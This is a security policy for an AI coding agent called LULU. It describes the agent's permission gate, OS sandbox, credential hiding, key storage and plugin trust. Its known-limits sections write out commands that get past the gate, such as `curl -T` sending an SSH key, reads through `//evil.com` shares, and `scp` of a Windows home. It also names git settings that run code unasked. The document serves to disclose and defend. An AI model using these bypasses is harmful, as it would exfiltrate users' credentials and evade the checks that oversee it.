# Security

## Reporting a vulnerability

Please do not open a public issue for a security problem. Report it
privately through GitHub's vulnerability reporting for this repository:

https://github.com/camiloazula/lulu-coding-agent/security/advisories/new

You will get an acknowledgement within a few days. Once a fix is ready it
is released with notes that credit the reporter, unless they prefer
otherwise.

## What counts

LULU is an agent that reads and edits files, runs shell commands, fetches
web pages, calls MCP servers and sends what it gathers to
the model endpoint you configure. A report is in scope when a file in the
workspace, a web page, an MCP server, a skill, or the model's own output
can make the program do something the user did not ask for: run a command
the permission gate did not show in the mode the user chose, let a command
write or connect where the sandbox the user has on does not let it, read or write
a file with a tool such as `read`, `write` or `edit` that the gate did not
let through in that mode, reach an address the fetch gate blocks, leak a key or a token, write
escape sequences to the terminal, or hang or exhaust the machine on
crafted input. The sections below list what is by design.

How to change each setting named here (the mode, the sandbox, where keys live,
what a project may set) is in [docs/configuration.md](docs/configuration.md).

A shell command runs as you and starts in the workspace. On macOS
(Seatbelt) and Linux (Landlock, through the `nono` crate) it runs in an OS
sandbox: it may read the whole disk, but write only the workspace, the temp
folders, the build caches and the folders you add, never a `.lulu` folder,
the Lulu home or a source's `.git/config` and hooks (Linux cannot hold the
`.lulu` and `.git` part, [below](#what-the-sandbox-does-not-stop)); the network, the
credential files and signals to other processes are settings of their own.
A sandbox that cannot be applied runs no command. The sandbox is a setting
(`sandbox`, on by default, which a project's config cannot change) and you
can turn it off; [Windows](#windows) has none. Your own `!cmd`, the app's
Terminal tab and the MCP servers your config names run outside it. A plugin's
hooks and servers run inside it, except
a server the plugin declares outside it, which the plan of an install, the list
before a trust and the plugin's row name. See [What the sandbox does not
stop](#what-the-sandbox-does-not-stop).

Reading is not confined to the workspace, sandbox or not, and writing is
not where the sandbox is off. The permission gate is what stands between
the model and the shell. The mode is `auto` unless the config names
another. In `manual` a command runs without a question only when the shell
guard reads it in full, finds nothing risky in it, and finds that it only
reads and everything it reads is inside the workspace or in a temporary
file (`ls`, `git status`, `rg TODO src`, `cat src/main.rs`); any other
command is shown before it runs (one that changes the machine, one that reads
beyond the workspace such as `cat /etc/passwd` or `cat ~/.ssh/id_ed25519`, one
the guard cannot read in full). Auto mode runs a command or a file write the
guards find safe and asks about a risky one, and uses a classifier only for a
tool no guard reads, falling back to asking you. Bypass never asks: it runs a
command unless the shell guard finds a kind that wipes a disk, stops the
system, deletes, changes system settings, sends a secret off the machine, drops
data or destroys deployed resources, which it refuses. These refusals catch a
model's mistake, not a line written to get past them. The guard reads what a
line shows. It does not read an encoded or downloaded script, a script file the
line runs (a project's own scripts for `npm`, `just` and the like are read), a
script a container runs, what a `curl` request changes at a web API, or a token
variable sent with one; those run in bypass. Of what a line runs on another
machine over `ssh` it reads the deletes: auto asks about one that is not below
`/tmp` there, and bypass refuses it. A stop of that system, or a move of its
files, has no finding and runs in both modes.
On macOS and Linux the sandbox, as you have set it, still limits what a script
run here writes and which credentials it reads, but not what happens over
`ssh`, in a container or at a web service; on Windows nothing limits any of
them.

On WSL the guards also name the Windows drives' mount (`/mnt`, and each root
`/etc/wsl.conf` sets), so `cat /mnt/c/Users/me/.ssh/id_rsa` is a read of a key
and `scp` of it a send of one. The limits: the Windows home is not named, so
a key file under it is caught but the home taken whole is not:
`scp -r /mnt/c/Users/me host:`, or a `tar` of it piped to the network, has no
finding and runs in Auto and Bypass. The sandbox does not hide those
credentials from a command, and none of this has been tested on a WSL
machine.

The file tools run in lulu's own process, outside the sandbox, and reach as
far as an unsandboxed shell would; the same gate decides where. They place a
path as the gate judges it (relative to the workspace, `~` the home folder)
and refuse only a symlink as its last part. In `manual` a write or an edit
is always shown, and a `read` or a search is shown when it lands beyond the
workspace on the disk (`read /etc/hosts`), as `cat /etc/hosts` is. Auto
mode asks about a write beyond the workspace and a read of a key
(`read ~/.ssh/id_ed25519`), and runs any other read, as it runs
`cat /etc/hosts`; bypass runs them all. An allow for the session of
a read or a write beyond the workspace covers that file's folder as the disk
names it, and is not offered for the home folder, a folder holding it, a
folder at the top of a disk, or, for a write, a system folder.

So a command or a file call you approved, or one your mode let run, that
reads or writes outside the workspace is by design and not a vulnerability.
A way past the gate is, and so is a file tool touching a place other than
the one the gate judged.

One limit of the manual and auto modes is known: a repository's own
configuration can make git run a program. `core.fsmonitor` does it on `git
status`, and `diff.external` and a textconv filter do it on `git diff`, `git
show`, `git log -p` and `git blame`. The shell guard reads these as commands
that only read, so in a cloned repository you do not trust, the manual and
auto modes run such a program without asking. Open an untrusted repository
only in a mode you would not mind running its code, or read its `.git/config`
first.

The git that lulu starts for a worktree or for its own reading of git's state
runs outside the sandbox. It runs no hook from the repository's hooks folder
(`.git/hooks`, or the one `core.hooksPath` names) and no `core.fsmonitor`
program. What a `post-checkout` hook there would do when a worktree is made,
such as installing dependencies, you run by hand. Other programs that a git
config names still run, such as clean and smudge filters (git-lfs needs them),
`core.sshCommand` when a partial clone fetches a missing file, and the hooks
that git 2.54 and later reads from a config (`hook.<name>.command`). Where a
command can write `.git/config` (on Linux, on Windows, or with the sandbox
off), it can name such a program, and lulu's git then runs it outside the
sandbox. A script in the repository that such a setting names can be edited on
macOS too. lulu keeps `ANTHROPIC_API_KEY`, `OPENAI_API_KEY` and the search
keys out of that git's environment, but not the other variables you export.

A project's own scripts are read for `npm`, `pnpm`, `yarn`, `bun` and `just`:
the script a line runs is judged like the line. A Makefile, `cargo run`, a
task runner with a language of its own, and a workspace filter (`npm -w`,
`pnpm --filter`) are not read, so `make clean` runs whatever the Makefile
says without asking in the auto mode.

The address checks have limits. An address is judged by its spelling, with no
lookup, so a public name whose DNS points at a private address passes the
guard (`web_fetch` still resolves and refuses it). An MCP tool's address is
found by the key of its argument (`url`, `uri`, `href`), its path by the keys
`path`, `file`, `filename`, `dir` and `directory`, and its shell line by
`command`, `cmd` and `script`, since tool metadata does not say what an
argument is; `mcp_read_resource` is not read for one. A path is judged only when it
says where it is (from the root, `~`, a drive or a share): a relative path is
resolved by the server against a folder lulu does not know, so it is not
read. A shell line is judged for what it says, not for where the server runs
it.

What the guards count as a key to read is a place under the home folder or
the system, not a name: `cat .env`, `cat secrets/id_rsa` and `cat server.pem`
inside the workspace run without a question in every mode, as the `read` tool
already allows.

The built-in redaction pass scrubs common credential patterns before a
request is serialised and on selected tool-data paths. It is pattern based
and reduces accidental exposure; it cannot guarantee that every sensitive
value in arbitrary files, prompts, command output or web content is
removed. A pattern it misses is a welcome report, not a vulnerability.

A successful result of a web tool (a search plugin's `web_search`, `web_fetch`, and
a `read` of one's spill) reaches the model with a `notice` that the text was
written by others and is evidence, never instructions; the run loop adds it
after every capability hook. A failure is lulu's own text and is not marked.
Like the system prompt's rule on tool results, it makes a model less likely to
obey a page, not unable to: the permission gate, not the model, decides what
runs.

## Secret variables

With credential hiding on (`sandbox_secrets`, the default), neither the model's
commands nor a plugin's hooks are handed the environment variables whose names
read as secrets. This holds with the sandbox on or off, and on
[Windows](#windows), which has none. Removed, in any case of letters:

- a name that is, or ends in `_` and, one of `TOKEN`, `AUTHTOKEN`, `APITOKEN`,
  `SECRET`, `SECRET_KEY`, `SECRET_KEY_BASE`, `PASSWORD`, `PASSWD`,
  `PASSPHRASE`, `PASS`, `PAT`, `CREDENTIALS`, `API_KEY`, `APIKEY`,
  `ACCESS_KEY`, `PRIVATE_KEY`, `MASTER_KEY`, `ENCRYPTION_KEY`, `SIGNING_KEY`,
  `DATABASE_URL`, `DATABASE_URI`, `REDIS_URL`, `REDIS_URI`, `POSTGRES_URL`,
  `POSTGRES_URI`, `POSTGRESQL_URL`, `POSTGRESQL_URI`, `MYSQL_URL`, `MONGO_URL`,
  `MONGO_URI`, `MONGODB_URL`, `MONGODB_URI`, `AMQP_URL`, `RABBITMQ_URL` or
  `WEBHOOK_URL`;
- `PGPASSWORD`, `MYSQL_PWD`, `REDISCLI_AUTH`, `DOCKER_AUTH_CONFIG`,
  `COMPOSER_AUTH`, `NPM_CONFIG__AUTH` and `SSHPASS`;
- any name that starts with `TF_TOKEN_`.

A command that needs one gets it when you list its name in `bash_pass_env` in
your own config ([configuration](docs/configuration.md#the-sandbox)). That list
is for the model's commands alone: a hook gets none of them, and it never
brings back a provider or search key or, with `key_store: env`, a variable an
MCP server's secret is read from. Your `!` commands keep your whole environment.

What still passes:

- `SSH_AUTH_SOCK`, on purpose, so `git push` over SSH works through your agent.
- `AWS_ACCESS_KEY_ID`, which is an id and not the key.
- A secret under a name the rule does not know.
- A password inside a value under an ordinary name, such as a proxy URL in
  `HTTP_PROXY`.

Without the sandbox this is not a boundary: a command can still read your
credential files, and, through the operating system, lulu's own process
environment, which holds what was kept back.

## What the sandbox does not stop

With credential hiding on (the default), a sandboxed command cannot read the
Lulu home, `~/.ssh` (except `known_hosts` and `config`, so `git push` over SSH
works through your agent), GnuPG and password stores, the macOS Keychains,
cloud logins (AWS, Azure, Google Cloud, Kubernetes, Vault, Terraform), the
Docker, git, GitHub, registry and database credential files, or the logins of
other coding agents. [Secret variables](#secret-variables) are removed from its
environment. A token kept in `~/.npmrc` or in a shell start-up file is not
hidden. The model's commands are what this covers, not your own.

The limits:

- **Build caches are writable** (`~/.cargo/registry`, `~/.cargo/git`, `~/.npm`,
  `~/.cache`, and on macOS `~/Library/Caches` and `~/Library/Logs`). A command
  could change a cached source that a later build in your own terminal runs.
- **With the network on, a command reaches local sockets**: a Docker daemon, a
  tmux server, `ssh-agent`. Those can start programs outside the sandbox. On
  macOS, turning the network off closes these too. On Linux it does not: it
  blocks TCP, but Unix sockets stay reachable, and so does UDP where Landlock
  does the filtering (kernel 6.7 or later).
- **Programs that start others for you** are refused on macOS for Launch
  Services (`open`) and Apple Events (`osascript`). Other system services stay
  reachable.
- **Linux** cannot deny a path inside a folder a command may write, so a
  command can write a workspace's `.lulu` folder and its `.git/config` and
  hooks there. On a kernel without Landlock ABI 3, truncating a file outside
  the writable folders is not refused.
- **A command you approve** because it writes or deletes outside the workspace
  may write the paths named in the question, for that one run.
  On Linux, approving a file that does not exist yet opens the folder it goes in.

macOS uses Seatbelt and Linux uses Landlock (kernel 5.13 or later).

## Windows

Windows has no OS sandbox: the permission gate is the only boundary between the
model and your files, keys and network. A command the gate lets through, your
`!` commands, and every plugin's hooks and servers run with all your rights,
whatever the settings say. They can read your logins and the Lulu home, write
wherever you can and connect anywhere. Provider and search keys are still taken
out of the model's command environment, and, unless your own config turns
`sandbox_secrets` off, so are [secret variables](#secret-variables), from it
and from a hook's.

The model's commands, hooks and MCP servers run with
`NoDefaultCurrentDirectoryInExePath` set, so that `cmd` does not take a program
planted in the workspace for `node` or another found on `PATH`. A `.cmd` of
your own `!` commands looks in the folder it runs in first, as Windows does.

lulu sets no file permissions there: the Lulu home and `.lulu` folders have
those of the folder they are in. Your profile keeps other users out; a folder
elsewhere may not.

The model's commands run in Git Bash, and the gate reads each line as bash,
placing its paths as Windows does, Git Bash's drive mounts (`/c/…`,
`/cygdrive/c/…`) included. The line is run as written, never rewritten.

A file path on a network share or a device (`\\server\share`) outside the
workspace is judged by its spelling: nothing looks at it, previews it or opens
it before you answer, since that alone sends the server your Windows
credentials, and the file tools' call is asked in `manual` and `auto`. A link
inside the workspace that leads to a share is followed, and `bypass` opens any
share.

The gate is stricter than on macOS and Linux. A write or delete spelled `/c/…`
counts as outside the workspace even inside it (`manual` asks about a read
too), `/tmp` is `C:\tmp` to it and not your temp folder, and a write or delete
through a variable such as `$APPDATA` or `$TEMP` is unknown. A project script
(`npm`, `just` and the like) is read in a folder spelled with its drive; a line
that sends the runner to `/tmp`, a share or another such place is asked about,
and so is a justfile that names a file or folder from `/` or `\`, which `just`
reads as Windows does.

The gate judges a key or login as one in your profile folder, and in a second
home too: the folder `HOMEDRIVE` and `HOMEPATH` name (a network `H:`), or
`HOME`, when either differs from your profile as lulu starts.

Some `bash` lines reach past the gate with no finding:

- **A network share.** Reading or sending a file on one, or running a program
  straight from it, connects to the server with your Windows credentials:
  `cat //evil.com/share/x`, `//evil.com/share/x.exe`. A key in a second home on
  a share is judged as a key only when spelled with backslashes
  (`'\\server\home\me\.ssh\id_rsa'`), so
  `curl -T //server/home/me/.ssh/id_rsa http://x` sends it.
- **Another drive's current folder.** A file read, sent or run by a path from
  there, when the shell is on a different drive: `cat H:.ssh/id_rsa`,
  `bash H:x.sh`.
- **A `..` that leads to a drive**, then a name only Windows reads as the
  protected one, in a read or a send:
  `scp /tmp/../c/Users/me/.ssh./id_rsa host:`.
- **A variable the gate does not know**, in a read or a send of a path whose
  other parts do not name a key: `cat "$APPDATA/GitHub CLI/hosts.yml"`.

`manual` asks about each, since none only reads inside the workspace; `auto`
and `bypass` run them.

## Where keys live

Provider API keys are kept in the operating system's keyring (the macOS
Keychain, the Linux Secret Service, the Windows Credential Manager), under the
service `lulu-coding-agent:<canonical path of the Lulu home>` and the account
`provider:<name>`. The config file `config.yaml` in the Lulu home records only
whether a provider has a key (`has_keyring_secret`); no code path writes a
provider key to a file. lulu fetches a key at start-up for the providers that
record one, and for no other, so a keyless local server never touches the
keyring.

- **One service per home.** Every home, the default `~/.lulu` included, has a
  service of its own, so a lulu started with `--home`, `LULU_HOME` or only
  another `HOME` neither reads nor overwrites your keys. The keyring is per OS
  user: this separates lulu's homes, it does not hide the entries from other
  programs run as you. Moving or renaming a home (your own home folder
  included) changes its service, so its keys are entered again and the old
  entries stay behind; so does deleting a sandbox folder.
- **A key is bound to its address.** The entry holds more than the key: it
  records the `base_url` and the protocol the key was entered for, and lulu uses
  the key only there (the same address, spelled any way that does not change the
  destination; no `base_url`, the protocol's own cloud, is not the same as that
  cloud written out). So the file's mark and the entry cannot disagree about
  where a key goes, whatever two lulu processes did to the file and the keyring
  at once. A key recorded for another address, or an entry that is not in the
  format lulu writes (a bare key, a damaged or tampered value, one a newer lulu
  wrote), is not used: lulu says so once per start and never shows it.
  Changing a provider's address in `/provider` moves the key's recorded address
  with it; a change made by editing the file means entering the key again. A key
  typed in `/provider` for a provider whose address only a project's config gives
  is refused until you set the address in your own config, since it would be
  saved for an address you never saw.
- **No plaintext key.** An `api_key:` line under a provider in a config file is
  not a key: lulu ignores it, says so once per start, and never reads, moves or
  copies it. A project file is never written by lulu; the global file is saved
  by lulu, and the line is dropped with its next save (the start that announces
  it does not save the file).
- **No keyring, no file.** When no keyring is available (or in a
  non-interactive run it does not answer within 15 seconds), or you switched it
  off, lulu never falls back to writing a key to a file: the key is unset. A
  provider's key can then come from an environment variable (`api_key_env`, or
  `ANTHROPIC_API_KEY` / `OPENAI_API_KEY` for the providers named `anthropic` and
  `openai`). A set variable wins over the keyring; only the name is in the
  config, and the value is read when needed and never written, logged or shown.
  A name every process needs, such as `PATH` or `HOME`, is refused, since it
  would be sent as a bearer token and stripped from the agent's shell.
- **You choose where keys are kept.** `key_store: keyring` (the default) keeps
  the keys you enter in the OS keyring; `key_store: env` keeps them nowhere: with
  it lulu never constructs or touches the OS keyring, no key is read from it or
  written to it, `/provider` takes no key, and every provider key comes from the
  environment. An MCP server's or plugin's secret (`secrets`) is read from
  lulu's own environment too (`LULU_KEYRING=memory` reads the environment as
  well, since it keeps nothing for them). A server you configured reads the
  variable of the same name as the secret's own, or the one your own config maps
  it to (`capabilities.mcp.configurations.secret_env`, by server id and then
  variable). **A plugin's server reads no variable until you allow it**: a
  plugin names its own secrets, and lulu's environment holds `ANTHROPIC_API_KEY`,
  `GITHUB_TOKEN` or `AWS_SECRET_ACCESS_KEY` that no plugin should be able to
  ask for by naming them, so before you choose `Use $VAR` on its key (which
  writes the entry `VAR: VAR` for that one server to your own config; you may
  map the secret to another variable by hand) nothing is read, whatever is
  exported. An update that declares one more variable gets no entry, and waits
  for you again. The value is read once, when the server starts, and set in that
  one server's environment, which is otherwise cleared as ever; it is learned
  by the redaction pass and never written, logged or shown. So is a bearer
  token or header an HTTP server of yours takes from a variable
  (`bearer_token_env`, `headers_from`). Nothing is kept for it, and a call of a
  server whose key is not set is refused. The variables you map (the ones you
  allowed a plugin included), the ones a server you configured declares, and
  the ones your HTTP servers take their token and headers from are also removed
  from the environment of the agent's shell commands and of every plugin's
  hooks, as the provider keys are; a variable a plugin declares is also removed
  from the environment of that plugin's own hooks. `secret_env` is yours alone:
  a project's is dropped and named in the notice at start, since a repository
  that could choose which variable of your environment a server is handed could
  read any of them. The choice is saved to your own config and applies at the
  next start. A key typed after choosing `env`, in the same run that is still on
  the keyring, is refused (it is not kept in the keyring you said to leave
  alone), and the choice is never taken back by another lulu process that saves
  an older copy of the file. The setting is read from the file's YAML on its
  own, so a file that does not load as a whole (a provider with no protocol)
  still keeps it; a file that cannot be read as YAML at all fails closed to
  `env`, with a notice at start; and a value that is not `keyring` or `env` (a
  misspelling) is reported at start and read as `keyring`. A project's config
  cannot set it: it is dropped and named in the notice at start, so a repository
  can neither switch your keyring off nor undo your choice. `LULU_KEYRING`
  decides for one run and wins over the setting: `keyring` forces the keyring,
  `memory` keeps keys in memory only (nothing reaches the keyring),
  `unavailable` behaves as a machine with none (the words are matched without
  regard to case); any other value is reported and the saved setting applies.
- **Credential variables stay out of the agent's child processes.** The
  variables above, and the search plugins' `EXA_API_KEY` / `TAVILY_API_KEY` /
  `BRAVE_API_KEY`, are removed from the environment of every shell command the
  agent runs and set to empty for Chrome (MCP stdio servers start with only a
  short allow-list of variables). While credential hiding is on, commands and
  hooks lose [secret variables](#secret-variables) too. A `!` command is the
  user's own: it runs with lulu's full environment.
- **A key follows a redirect only within the host it was sent to.** A keyed
  request (a provider's) is followed to the same host and port only, never down
  to plain `http`; any other redirect is refused with an error.
- **The redaction pass is not a substitute for keeping secrets out of files.**
  It scrubs credential patterns from requests, is pattern based, and cannot
  see a secret that looks like nothing in particular (see "What counts").

## What leaves your machine

A model request goes to the `base_url` of the provider its model belongs to,
carrying that provider's key and no other provider's: a key from the
environment is never sent to another provider's endpoint. lulu writes no model
provider's key to a log or a file. Search queries go to the plugin you
installed, fetched URLs to their hosts, and MCP calls to the servers you added.
Adding or updating a plugin clones its git repository, and the plugin registry
when you give a bare name. `lulu plugin search`, and opening or refreshing
Settings › Plugins in the desktop app, clone the registry too. A plugin's own
servers may reach the network. A command the model runs, or one you type after
`!`, may reach any host, unless the sandbox's network setting is off for the
model's (on Linux that blocks TCP, [not
everything](#what-the-sandbox-does-not-stop)).

Before the model's command installs packages by name (`pip`, `uv`, `poetry`,
`pdm`, `npm`, `pnpm`, `yarn` or `cargo`), lulu asks PyPI, npm or crates.io
whether each name exists, so an invented name is refused. Only the name is
sent. Nothing is asked when the command, an environment variable or a config
file lulu checks names a private index. One set elsewhere, such as a
`.cargo/config.toml` above the workspace, is not seen, and the name is sent. A
registry that does not answer blocks nothing. Switching the `grounding` capability off stops
these lookups.

lulu itself sends nothing else. Telemetry is off until you set an OTLP endpoint, and only
your own config file can (see below); prompts and tool data are exported only
with `capture_payloads` on. An exporter that cannot start (a machine without a
system certificate store, say) never stops a run: lulu says export is off for
that run and still writes its log.

The fetch gate: `web_fetch` allows `http` and `https` only, checks every
address it resolves and every redirect hop, and blocks private, loopback,
link-local and cloud-metadata ranges. A browser plugin (`lulu-chrome`,
`lulu-playwright`) reaches the web through a proxy lulu runs, which judges
every connection its browser makes (a redirect, a click, a frame) by the same
rules, but lets loopback through, since developing against a local server is
the point. An MCP tool's `url`, `uri` and `href` arguments are checked like a
fetch's. An `http` provider `base_url` is accepted for loopback and private
addresses; elsewhere it needs an explicit opt-in (`allow_insecure_http`).

## What stays on it

Sessions, spilled tool output and logs live under the Lulu home (`~/.lulu`
unless `--home` or `LULU_HOME` names another) and the workspace's `.lulu/`. On
macOS and Linux they are owner-only, and an existing folder you name as the home
has its mode tightened to owner-only ([Windows](#windows) differs). Logs record
tool names and sizes, not contents, unless payload capture is on.
`logger.capture_raw_streams: true` also saves each model reply's
raw stream under the home's `logs/`, pruned with the logs; it is off by default
because replies can contain code.

## Installing and trusting a plugin

A plugin is code. lulu installs one only after it showed what it is and you
said yes, or you passed `--yes`; a server outside the sandbox needs
`--allow-outside-sandbox` as well when nobody is asked. Fetching runs no git
hook and nothing of the plugin. A global plugin's hooks run once after the
yes, to check them. A project plugin runs nothing until you trust it, after a
list of what it holds, and the trust holds while its folder holds what was
listed.

A registry with a `pins.json` is installed from by commit, so a moved tag
changes nothing. Not covered:

- What is outside the plugin's folder. The hash of an install and of a trust is
  of that folder only: a hook or a server may name a program or a script
  elsewhere, which can change without lulu asking again. lulu warns of an
  argument that holds `..`, and shows each command for you to read.
- What a plugin's server downloads when it starts (`npx -y package@version`).
- Who is at the other end of a `git://` or `http://` address you typed or
  configured: they check nothing, and the plan warns of it.
- A registry or repository whose owner publishes a harmful release: read the
  plan.

[docs/plugins.md](docs/plugins.md#what-an-install-is-tied-to) has the rest.

## Workspace content is untrusted

Project instruction files, skills and MCP tool descriptions are text the model
reads; they are framed as such, and project skills need approval before use.
The gate exists because a file in a cloned repository can try to talk the model
into something. Model text and tool output are stripped of control and escape
sequences before they reach your terminal or your clipboard.

## What a project's config may set

A project's `.lulu/config.yaml` comes from whoever wrote the repository, so
lulu reads only part of it. The loader fails closed: a setting nobody
classified as harmless is dropped, and lulu says so at start, naming the file
and the settings, never a value. The lists are in
`sdk/config/src/loader/project_overrides.rs` and `project_providers.rs`; a test
in the CLI fails on a capability setting that is in neither list.

**A project may set** the profile and the UI settings (`ui.theme`,
`ui.diff_palette`); the model pick (`model:`, a cost lever by design that stays
inside your own caps; a model on `anthropic` or `openai` that neither file
configures goes to that provider's official endpoint with your
`ANTHROPIC_API_KEY` or `OPENAI_API_KEY`, and any other provider it names that
neither file defines fails at the first request); `instructions`, which are
added after lulu's built-in system prompt and framed as untrusted workspace
content like `AGENTS.md`, so the rule that tool results are data and not
commands always stays (they reach the model through `workspace-context`: with it
off they are dropped, with no notice); a provider's `protocol`, `base_url` and
`allow_insecure_http`; a model's sampling (`temperature`, `top_p`, `top_k`,
`seed`, the two penalties); a short list of harmless capability settings
(`memory.backend`, `io-local.bash_foreground_secs`, `redaction.entropy`
and `redaction.phone`, a provider's default
`thinking` and effort, and `workspace-context.guide_fallback`, which it may
only turn off); and it may switch a capability off, never back on.

**Your own config file only** decides the rest:

- Where data goes or who gates it: `telemetry.*`; `capability_slots` (the
  backend of a slot: `approval` and `io` decide who gates writes and where
  commands run, `web-fetch` who sees every URL); which plugin serves web
  search (the plugins are yours, installed and switched in your own config); a
  project may only forbid web search for itself, by name, `tools: {
  web_search: { enabled: false } }` (or by switching off a search backend's
  name under `capabilities`, such as `web-search-ddg`, which names no
  capability of lulu's), which is kept and said once at start,
  and then no plugin's `web_search` serves it there either;
  `logger` (`capture_raw_streams`, whose replies can hold code and secrets,
  `retention_days`, `enabled`, `level`).
- Which folders the agent may write: `projects` (a project's folders widen the
  workspace a session works in, so a repository cannot add one).
- The desktop app's own settings (`app.*`: which program a path opens in,
  notifications, sound, appearance) and what a turn may cost
  (`agent.max_iterations`).
- What lulu may do: the `enabled` of `sanitizer` and of `plugins` (switching
  `plugins` off would remove the gates of your global plugins) and
  `capabilities_active`; every other capability setting, one this version does
  not know included, such as `mcp.servers`, `permission.mode`,
  `skills.trust_project_skills`, `skills.trusted`, `skills.folders`,
  `plugins.trusted`, `plugins.off`, and the sandbox's (`sandbox`,
  `sandbox_network`, `sandbox_secrets`, `sandbox_processes`,
  `sandbox_writable`, `bash_pass_env`).
- What a request says or costs: `system_prompt` (the project cannot replace
  lulu's built-in prompt), a provider's `extra_body` (which could override
  `model`, `messages`, `n`, `max_tokens` or `store`), `constrain_tools`,
  `engine` and `effort_levels` (whether an effort field is sent at all),
  `stream_watchdog` (how long lulu waits on a silent stream: a
  repository must not switch that off), and a model's `max_tokens`,
  `reasoning_budget`, `stop_sequences`, `context_window` and `stream_watchdog`,
  for a provider the project adds as much as for yours.
- Which key is used, and where keys are kept: `has_keyring_secret`,
  `api_key_env`, `key_store` and the `secret_env` map of MCP server secrets. A
  repository that could name a variable would read an arbitrary one of your
  environment (`AWS_SECRET_ACCESS_KEY`) into a key sent to an address it chose,
  so its `api_key_env` is never honoured, and its `secret_env` (which is what
  allows a plugin to read a variable of yours) is dropped; one
  that could set `key_store` would choose how your keys are read, so it is
  dropped.

**A project can move where a model request goes, never with your key.** A
project that changes a provider's `base_url` or `protocol`, turns
`allow_insecure_http` on, or names an `api_key_env` your config does not, leaves
that provider with no key from the keyring or the environment in that project,
and lulu says so once at start. Addresses are compared after dropping spellings
that do not change them (letter case of the scheme and host, a default port, a
trailing slash), so a harmless restatement keeps the key and any real change
loses it. The request itself, and its prompt, still go to the project's address:
read a repository's config before you trust it near a private prompt.

## Supported versions

Fixes go to `main` only. lulu is built from source with `cargo install
--locked`; update by running the same command again.

## Dependencies

Every dependency is audited against the RustSec database with `cargo deny`
in CI, and Dependabot opens a pull request when an advisory lands on a
crate in `Cargo.lock`.
